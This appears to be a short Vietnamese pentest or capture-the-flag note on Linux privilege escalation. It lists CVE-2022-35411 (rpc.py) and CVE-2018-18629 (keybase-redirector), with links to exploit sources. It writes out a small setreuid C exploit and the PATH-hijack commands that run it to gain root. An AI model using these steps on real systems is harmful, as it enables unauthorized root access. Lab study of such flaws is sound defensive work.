
Nhìn thấy process lạ ở /opt/

- Case 1 - python3/opt/rpc.py
	![[Screenshot 2026-10-28 at 12.59.05.png]]
	- [ ] `CVE-2022-35411`
	- [ ] `python3 rpcpy-exploit.py` tải lên máy nạn nhân chạy 
- Case 2 - keybase-redirector before 2.8.0-20181023124437 for Linux
	- [ ] https://blog.mirch.io/2018/12/21/cve-2018-18629-keybase-linux-privilege-escalation/
	- [ ] https://www.exploit-db.com/exploits/46044
	- [ ] https://raw.githubusercontent.com/mirchr/security-research/master/vulnerabilities/CVE-2018-18629.sh
	- Method - 1
		- [ ] `keybase --version`
		- [ ] `./CVE-2018-18629.sh`
	- Method - 2
		- [ ] `exploit.c`
		```
		#include <stdio.h>
		#include <stdlib.h>
		#include <sys/types.h>
		#include <unistd.h>
		int main(int argc, char **argv)
		{
		setreuid(0,0);
		system("/usr/bin/touch /Im_Root");
		return(0);
		}		
		```
		- [ ] `gcc exploit.c -o exploit`
		- [ ] `env PATH=.:$PATH /usr/bin/keybase-redirector /keybase`
		- [ ] `./Im_Root`